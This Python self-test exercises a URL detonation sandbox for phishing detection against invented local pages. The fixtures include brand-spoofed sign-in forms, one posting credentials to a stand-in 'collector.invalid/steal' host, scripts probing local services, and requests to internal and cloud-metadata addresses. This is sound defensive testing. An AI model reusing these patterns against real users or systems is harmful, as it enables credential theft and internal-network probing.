"""Checks of the sandbox service against pages served on the spot. Run it inside the sandbox container:

    docker compose exec -T sandbox python -m app.sandboxd.selftest

It starts a tiny web server on the loopback address of the container, lets exactly that address and port through the guard (the
only time the guard is relaxed), and visits invented pages: a plain page, a sign-in page, a hidden password field, a form that
sends elsewhere, a sign-in form built by a script, a sign-in form in a frame, redirects, a redirect to a refused address, a
download, a page that never answers, a page that starts too many requests, a PDF and an error page. The pages are invented and
say nothing about real phishing; they prove the browser part reports what it sees and refuses what it must.
"""
import json
import socket
import sys
import threading
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from time import sleep

from app.sandboxd import probe, server
from app.sandboxd.guard import allowed_for_tests

passed = failed = 0
SIGN_IN = "<html><head><title>Sign in to your PayPal account</title></head><body><h1>Welcome back</h1><form method=post action=/collect><input name=u><input type=password name=p><button>Log in</button></form></body></html>"
FORM = "<form method=post action=/collect><input name=u><input type=password name=p><button>Log in</button></form>"
PAGES = {
    "/ribbon": ("text/html", "<html><head><title>Staff portal</title></head><body><a href='/x'><img alt='Fork me on PayPal' width=60 height=20></a><h1>Sign in</h1>" + FORM + "<footer>We accept PayPal</footer></body></html>"),
    "/logo": ("text/html", "<html><head><title>Sign in</title></head><body><form method=post action=/collect><img alt='PayPal' width=80 height=20><input name=u><input type=password name=p></form></body></html>"),
    "/headline": ("text/html", "<html><head><title>Sign in</title></head><body><h1>Apple ID</h1>" + FORM + "</body></html>"),
    "/plain": ("text/html", "<html><title>Quarterly report</title><body><p>Nothing to enter here.</p><a href='/x'>more</a></body></html>"),
    "/login": ("text/html", SIGN_IN),
    "/hidden": ("text/html", "<html><title>Hello</title><body><form><input type=password style='display:none'></form></body></html>"),
    "/cross": ("text/html", "<html><title>Account</title><body><form method=post action='http://collector.invalid/steal'><input type=password></form></body></html>"),
    "/scripted": ("text/html", "<html><title>Loading</title><body><script>setTimeout(function(){document.body.innerHTML=\"<form action='/c'><input type=password></form>\"},300)</script></body></html>"),
    "/framed": ("text/html", "<html><title>Docs</title><body><iframe src='/login' width=400 height=300></iframe></body></html>"),
    "/many": ("text/html", "<html><body>" + "".join(f"<script src='/empty.js?n={n}'></script>" for n in range(70)) + "</body></html>"),
    "/empty.js": ("application/javascript", "/* nothing */"),
    "/pdf": ("application/pdf", "%PDF-1.4 invented"),
    "/meta": ("text/html", "<html><head><meta http-equiv=refresh content='0;url=/login'></head><body>one moment</body></html>"),
    "/sub": ("text/html", "<html><title>Hi</title><body><script src='/jump.js'></script><p>hello</p></body></html>"),
}
REDIRECTS = {"/hop1": "/hop2", "/hop2": "/plain", "/pa": "/pb", "/pb": "http://127.0.0.1:8099/internal", "/loop": "/loop", "/to-private": "http://127.0.0.1:8099/internal",
             "/jump.js": "http://127.0.0.1:8099/internal.js"}


class Pages(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def do_GET(self):
        path = self.path.split("?")[0]
        if path in PAGES:
            kind, body = PAGES[path]
            data = body.encode()
            self.send_response(200)
            self.send_header("Content-Type", kind)
        elif path in REDIRECTS:
            self.send_response(302)
            self.send_header("Location", REDIRECTS[path])
            data = b""
        elif path == "/download":
            data = b"MZ invented"
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", "attachment; filename=invoice.exe")
        elif path == "/slow":
            sleep(6)
            data = b"late"
            self.send_response(200)
        else:
            data = b"<html><title>Gone</title><body>not here</body></html>"
            self.send_response(404)
            self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)


def check(description: str, condition: bool) -> None:
    global passed, failed
    if condition:
        passed += 1
        print(f"PASS  {description}")
    else:
        failed += 1
        print(f"FAIL  {description}")


def main() -> int:
    trap = socket.socket()  # a service on the loopback address that the sandbox must never reach: it counts whoever connects
    trap.bind(("127.0.0.1", 0))
    trap.listen(5)
    trap.settimeout(0.2)
    trap_port = trap.getsockname()[1]
    PAGES["/probe-local"] = ("text/html", "<html><head><title>start</title></head><body><script>"
                             f"try {{ new WebSocket('ws://127.0.0.1:{trap_port}/socket'); }} catch (e) {{}}"
                             f"fetch('http://127.0.0.1:{trap_port}/data').catch(function () {{}});"
                             f"var x = new XMLHttpRequest(); x.open('GET', 'http://localhost:{trap_port}/data'); try {{ x.send(); }} catch (e) {{}}"
                             "</script></body></html>")
    web = ThreadingHTTPServer(("127.0.0.1", 0), Pages)
    port = web.server_address[1]
    threading.Thread(target=web.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{port}"
    allow = frozenset({("127.0.0.1", port)})
    brands = ["paypal", "microsoft", "apple"]

    shown = {}

    def visit(path: str, **extra) -> dict:
        shown[path] = probe.run({"url": base + path, "brands": extra.get("brands", brands)}, allow=allow)
        return shown[path]

    plain = visit("/plain")
    check("A plain page is reached with its status and type", plain["status"] == "ok" and plain["http_status"] == 200 and plain["content_type"] == "text/html")
    check("A plain page has no password field, no brand and no form target", plain["password_fields"] == 0 and plain["brands_mentioned"] == [] and plain["form_hosts"] == [])
    check("The host the page ended on is reported as a host only", plain["final_host"] == "127.0.0.1")
    check("The answer holds no page text, no address and no path", "Quarterly" not in json.dumps(plain) and "/plain" not in json.dumps(plain))
    check("The time used is reported", isinstance(plain["elapsed_ms"], int) and 0 < plain["elapsed_ms"] < 15000)

    login = visit("/login")
    check("A visible password field is counted", login["password_fields"] == 1)
    check("A brand named in the page title is reported", login["brands_mentioned"] == ["paypal"])
    check("A form that stays on the same host names that host", login["form_hosts"] == ["127.0.0.1"])
    check("The brand of the title is prominent", login["brands_prominent"] == ["paypal"])
    check("A page without a password field has no prominent brand", plain["brands_prominent"] == [])
    ribbon = visit("/ribbon")
    check("A brand named only in a ribbon and a footer is mentioned but not prominent", ribbon["password_fields"] == 1 and ribbon["brands_mentioned"] == ["paypal"] and ribbon["brands_prominent"] == [])
    check("A brand named by a logo inside the sign-in box is prominent", visit("/logo")["brands_prominent"] == ["paypal"])
    check("A brand named in the page heading is prominent", visit("/headline")["brands_prominent"] == ["apple"])
    check("A hidden password field is not counted", visit("/hidden")["password_fields"] == 0)
    cross = visit("/cross")
    check("A form that sends somewhere else names that other host", cross["form_hosts"] == ["collector.invalid"])
    check("The form is not submitted and its target is never contacted", cross["requests"] == 1 and cross["blocked"] == 0)
    check("A sign-in form built by a script is found", visit("/scripted")["password_fields"] == 1)
    framed = visit("/framed")
    check("A sign-in form inside a frame is found", framed["password_fields"] == 1 and framed["brands_mentioned"] == ["paypal"])
    check("... and the brand in its title is prominent", framed["brands_prominent"] == ["paypal"])
    check("The frame is counted", framed["iframes"] == 1)

    hops = visit("/hop1")
    check("Redirects are followed and counted", hops["status"] == "ok" and hops["redirects"] == 2)
    check("The final host is the one the redirects ended on", hops["final_host"] == "127.0.0.1")

    chain = visit("/pa")
    check("A redirect to a refused address is caught at the second hop too", chain["status"] == "refused" and chain["blocked"] >= 1)
    endless = visit("/loop")
    check("A redirect that never ends is stopped by the browser", endless["status"] == "unreachable" and endless["reason"] == "ERR_TOO_MANY_REDIRECTS")
    sub = visit("/sub")
    check("A redirect of a file the page loads is checked as well, and the page itself is still read", sub["status"] == "ok" and sub["blocked"] >= 1)
    local = visit("/probe-local")
    touched = 0
    for _ in range(5):
        try:
            trap.accept()[0].close()
            touched += 1
        except OSError:
            break
    check("A page that opens a web socket, a fetch and a request to a local service reaches nothing", local["status"] == "ok" and touched == 0)
    check("... and the refusals are counted", local["blocked"] >= 2)
    meta = visit("/meta")
    check("A page that sends the visitor on with a refresh tag is read at its final place", meta["status"] == "ok" and meta["password_fields"] == 1)

    private = visit("/to-private")
    check("A redirect to an address the guard refuses is stopped", private["status"] == "refused" and private["reason"] == "blocked_request")
    check("The refused request is counted", private["blocked"] >= 1)
    check("An address that is not allowed is refused before a browser starts", probe.run({"url": "http://127.0.0.1:1/", "brands": []}, allow=allow)["status"] == "refused")
    check("The cloud metadata address is refused", probe.run({"url": "http://169.254.169.254/latest/meta-data/", "brands": []})["reason"] == "private_address")

    download = visit("/download")
    check("A download is stopped and its type is reported", download["download"] is True and download["download_ext"] == "exe" and download["status"] == "download")
    check("Nothing of the download is kept: only the type is reported", "invoice" not in json.dumps(download))

    many = visit("/many")
    check("A page that starts too many requests is cut off", many["requests"] == probe.MAX_REQUESTS)
    pdf = visit("/pdf")
    check("A PDF is reported as a download of that type and not read for forms", pdf["status"] == "download" and pdf["download_ext"] == "pdf" and pdf["content_type"] == "application/pdf" and pdf["password_fields"] == 0)
    gone = visit("/missing")
    check("An error page is reported with its status", gone["status"] == "ok" and gone["http_status"] == 404)

    saved = probe.NAVIGATION_MS
    probe.NAVIGATION_MS = 1500
    slow = visit("/slow")
    probe.NAVIGATION_MS = saved
    check("A page that does not answer in time ends as a timeout", slow["status"] == "timeout")
    dead = probe.run({"url": "http://nothing.invalid.test.example.com/", "brands": []})
    check("A name that does not exist is reported as unreachable or refused, not as an error", dead["status"] in ("refused", "unreachable"))

    secure = https_fixture()
    if secure is None:
        print("SKIP  openssl is not available: the certificate check was not run")
    else:
        secure_port, secure_server = secure
        answer = probe.run({"url": f"https://127.0.0.1:{secure_port}/login", "brands": brands}, allow=frozenset({("127.0.0.1", secure_port)}))
        check("A page with a certificate that cannot be verified is still read", answer["status"] == "ok" and answer["password_fields"] == 1)
        secure_server.shutdown()

    # the service around the probe
    saved_allow = allowed_for_tests()
    import os
    os.environ["SANDBOX_TEST_ALLOW"] = f"127.0.0.1:{port}"
    door = ThreadingHTTPServer(("127.0.0.1", 0), server.Handler)
    threading.Thread(target=door.serve_forever, daemon=True).start()
    service = f"http://127.0.0.1:{door.server_address[1]}"

    def post(body, raw=None):
        request = urllib.request.Request(service + "/detonate", data=raw if raw is not None else json.dumps(body).encode(), headers={"Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(request, timeout=60) as answer:
                return answer.status, json.load(answer)
        except urllib.error.HTTPError as error:
            return error.code, json.load(error)

    with urllib.request.urlopen(service + "/health", timeout=5) as health:
        check("The service answers /health", json.load(health) == {"ok": True})
    code, answer = post({"url": base + "/login", "brands": brands})
    check("The service visits a page and reports the facts", code == 200 and answer["status"] == "ok" and answer["password_fields"] == 1)
    code, answer = post({"url": "http://127.0.0.1:1/"})
    check("The service refuses a forbidden address at the door", code == 200 and answer["status"] == "refused")
    check("A request without an address is rejected", post({"brands": []})[0] == 400)
    check("A body that is not JSON is rejected", post(None, raw=b"not json")[0] == 400)
    check("A body that is too large is rejected", post(None, raw=b"x" * 70001)[0] == 413)
    check("An unknown path is not served", post_status(service + "/other") == 404)
    killed = server.visit({"url": base + "/slow", "brands": []}, seconds=1)
    check("A visit that runs over its time limit is killed", killed == {"status": "timeout", "reason": "visit"})
    os.environ.pop("SANDBOX_TEST_ALLOW", None)
    check("The test allowance is gone after the checks", allowed_for_tests() == saved_allow)

    if "--show" in sys.argv:
        print()
        print("What the browser saw on each invented page (facts only):")
        print(f"{'page':<11} {'status':<9} {'type':<18} {'redirects':>9} {'password':>8} {'brands':<8} {'form goes to':<18} {'download':<8} {'blocked':>7}")
        for path, seen in sorted(shown.items()):
            print(f"{path:<11} {seen['status']:<9} {str(seen['content_type']):<18} {seen['redirects']:>9} {seen['password_fields']:>8} {','.join(seen['brands_mentioned']) or '-':<8} "
                  f"{','.join(seen['form_hosts']) or '-':<18} {str(seen['download_ext'] or '-'):<8} {seen['blocked']:>7}")
    print()
    print(f"Passed: {passed}   Failed: {failed}")
    return 0 if failed == 0 else 1


def https_fixture():
    """The same pages over HTTPS with a throw-away self-signed certificate, or None when openssl is missing."""
    import shutil
    import ssl
    import subprocess
    import tempfile
    if not shutil.which("openssl"):
        return None
    folder = tempfile.mkdtemp()
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", f"{folder}/k.pem", "-out", f"{folder}/c.pem", "-days", "1", "-subj", "/CN=localhost"],
                   check=True, capture_output=True)
    secure = ThreadingHTTPServer(("127.0.0.1", 0), Pages)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(f"{folder}/c.pem", f"{folder}/k.pem")
    secure.socket = context.wrap_socket(secure.socket, server_side=True)
    threading.Thread(target=secure.serve_forever, daemon=True).start()
    return secure.server_address[1], secure


def post_status(url: str) -> int:
    try:
        urllib.request.urlopen(urllib.request.Request(url, data=b"{}"), timeout=5)
    except urllib.error.HTTPError as error:
        return error.code
    return 200


if __name__ == "__main__":
    sys.exit(main())
